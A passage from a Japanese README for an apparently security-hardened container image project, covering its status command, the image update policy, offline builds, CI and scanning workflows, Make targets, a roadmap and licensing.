| Files（ファイル操作の許可・拒否） | 読み取り専用ルートと、各 tmpfs・ボリュームとそのモード |
| Network（通信） | 所属ネットワーク（internal か外部通信可か）、公開ポート、待ち受けポート、同じネットワークにいて通信できるコンテナ |
| Detection（検知条件） | sentinel のルールと、`falco` プロファイル起動時はそのコンテナに適用される Falco のルール |

`status` は読み取りだけを行います。`docker compose exec` での実行は exec 検知ではなく `audit.status_viewed`（info）として記録されるので、状況を閲覧したこと自体も SIEM で追えます。enforcer の `root` ユーザーと Docker ソケットは想定どおりで、その旨が表示されます。サードパーティのイメージは基本的なチェックのみで表示されます。

## 最新の状態を保つ

nginx・Redis・PostgreSQL の本体はリポジトリに含まれていません。ビルドのたびに公式イメージから取り込み、Debian の最新の修正を適用します。そのため、更新は再ビルドするだけで済みます。

| | 追従する範囲 | 新しいメジャーバージョンが出たとき |
| --- | --- | --- |
| nginx | 現在の安定版（`nginx:stable-trixie`） | 自動で切り替わる |
| Redis | 8系の最新（`redis:8-trixie`） | そのまま。Renovate が更新 PR を作成 |
| PostgreSQL | 17系の最新（`postgres:17-trixie`） | そのまま。データの移行が必要 |

CI は毎週再ビルドして公開します。手元のビルドを更新するときは、キャッシュを使わずにビルドします。

```sh
docker compose build --pull --no-cache && docker compose up -d
```

稼働中のコンテナは、入れ替えるまで古いバージョンのままです。毎日のスキャンは引き続き必要です。ビルド後に見つかった脆弱性と、再ビルドでは直らない脆弱性を検出します。同じソースでもビルドの時期によってバージョンが変わるため、本番では公開済みイメージを git SHA で固定してください。

## deb.debian.org に接続できない環境でのビルド

最小OSイメージとサービスのイメージは、ビルドのたびに `apt-get upgrade` でセキュリティ修正を取り込みます。apt に接続できない環境では、これを止めて、必要なパッケージが入ったビルダーイメージを指定します。

```sh
APT_UPGRADE=0 BUILDER_IMAGE=golang:1.27-trixie docker compose up -d
```

## CI と自動メンテナンス

| ワークフロー | タイミング | 内容 |
| --- | --- | --- |
| `site.yml` | `site/` を変更した main への push | 紹介サイトを GitHub Pages に公開 |
| `images.yml`（PR） | プルリクエスト | lint、ビルド（硬化チェック込み）、脆弱性スキャン、起動確認、ログ出力テスト、遮断のテスト、Kubernetes のテスト用クラスタへの展開 |
| `images.yml`（main・週次） | main への push、毎週月曜 03:00 JST | キャッシュなしのマルチアーキ（amd64・arm64）ビルド、GHCR への push、Cosign のキーレス署名、SBOM と来歴 |
| `scan.yml` | 毎日 06:00 JST | 公開中のイメージをスキャンし、修正版のある HIGH/CRITICAL が見つかれば再ビルドと Issue 作成 |
| `renovate.json` | 毎週月曜 | Go・ベースイメージ・Actions の更新 PR（Actions は SHA で固定、DB のメジャー版は個別 PR） |

> **スキャンの対象。** Debian パッケージ（`collect.sh` がコピーしたライブラリを含む）、Go のバイナリ、そして nginx・Redis・PostgreSQL の本体です。本体は、イメージに入れた SBOM を Bitnami の脆弱性データベースと照合して検査します。どれかを読み取れなかった場合はスキャンが失敗するため、「未検査」が合格と表示されることはありません。対象外：他のソフトウェアに静的リンクされたライブラリ（Redis の jemalloc など）と、Debian パッケージに属さず SBOM もないファイル（`os/tools/record-component.sh` で追加できます）。修正版のない脆弱性は報告しません。

更新 PR を受け取るには、リポジトリに [Renovate GitHub App](https://github.com/apps/renovate) をインストールしてください。

## Make ターゲット

| ターゲット | 内容 |
| --- | --- |
| `make up` / `make down` | OS レイヤーの起動・停止 |
| `make example-up` / `make example-down` / `make example-clean` | フルスタックのサンプルの起動・停止・削除 |
| `make lint` | 全 Dockerfile に hadolint |
| `make scan` | 全イメージに Trivy |
| `make smoke` | サンプルを起動して応答を確認 |
| `make test-logging` | ログ出力テスト |
| `make policy` / `make policy-check` | サービスポリシーの再コンパイル（と Falco の再読み込み）／全ポリシーの検証 |
| `make test-enforce` | 違反が設定どおりに遮断・許可・通知されるかのテスト |
| `make test-enforce-host` | ホストのサービスとして動かした場合の同じテスト（導入して削除する。sudo が必要） |
| `make example-build` | サービスのイメージをビルド |
| `make k8s-policy` / `make k8s-check` | Kubernetes の NetworkPolicy と監視用ポリシーを `policy.yaml` から再生成／最新かどうかを確認 |
| `make test-k8s` | `k8s/` を新しい kind クラスタに展開してテスト（kind と kubectl が必要） |
| `sudo make enforcer-install` / `sudo make enforcer-uninstall` | ホストのサービス（`ENFORCE=host`）の導入・更新／削除 |
| `make status` / `make example-status` | 稼働中の全コンテナのセキュリティ状況（`ARGS="--json"` やサービス名で絞り込み） |

## ロードマップ

- 学習によるサービス別 seccomp プロファイルとワークロード許可リスト
- イミュータブルなノードOS

## ライセンス

このリポジトリのコードは [Apache License 2.0](LICENSE) で提供します。ただし、次のものを除きます。

| パス | ライセンス |
| --- | --- |
| `os/sentinel/bpf/enforce.bpf.c` と、それをコンパイルした `os/sentinel/src/enforce.o` | GPL-2.0 または MIT（どちらかを選択）。遮断機能が使うカーネル関数の一部は、GPL 互換のプログラムからしか呼び出せないため |
| `os/sentinel/src/vendor/` | 第三者の Go ライブラリ。それぞれのディレクトリにあるライセンスに従います |

**ビルドしたイメージには、このライセンスの対象ではないソフトウェアが含まれます。** nginx・Redis・PostgreSQL と Debian パッケージには、それぞれのライセンスが適用されます。各イメージの `/usr/share/doc/<パッケージ>/copyright` と `/usr/share/licenses/` にライセンス文が入っています。記録済みのパッケージやソフトウェアのライセンス文が欠けていると、ビルドは失敗します。イメージを再配布したりサービスとして提供したりする前に確認してください。たとえば Redis 8 のライセンスは RSALv2・SSPLv1・AGPLv3 からの選択です（[Redis のライセンス](https://redis.io/legal/licenses/)）。
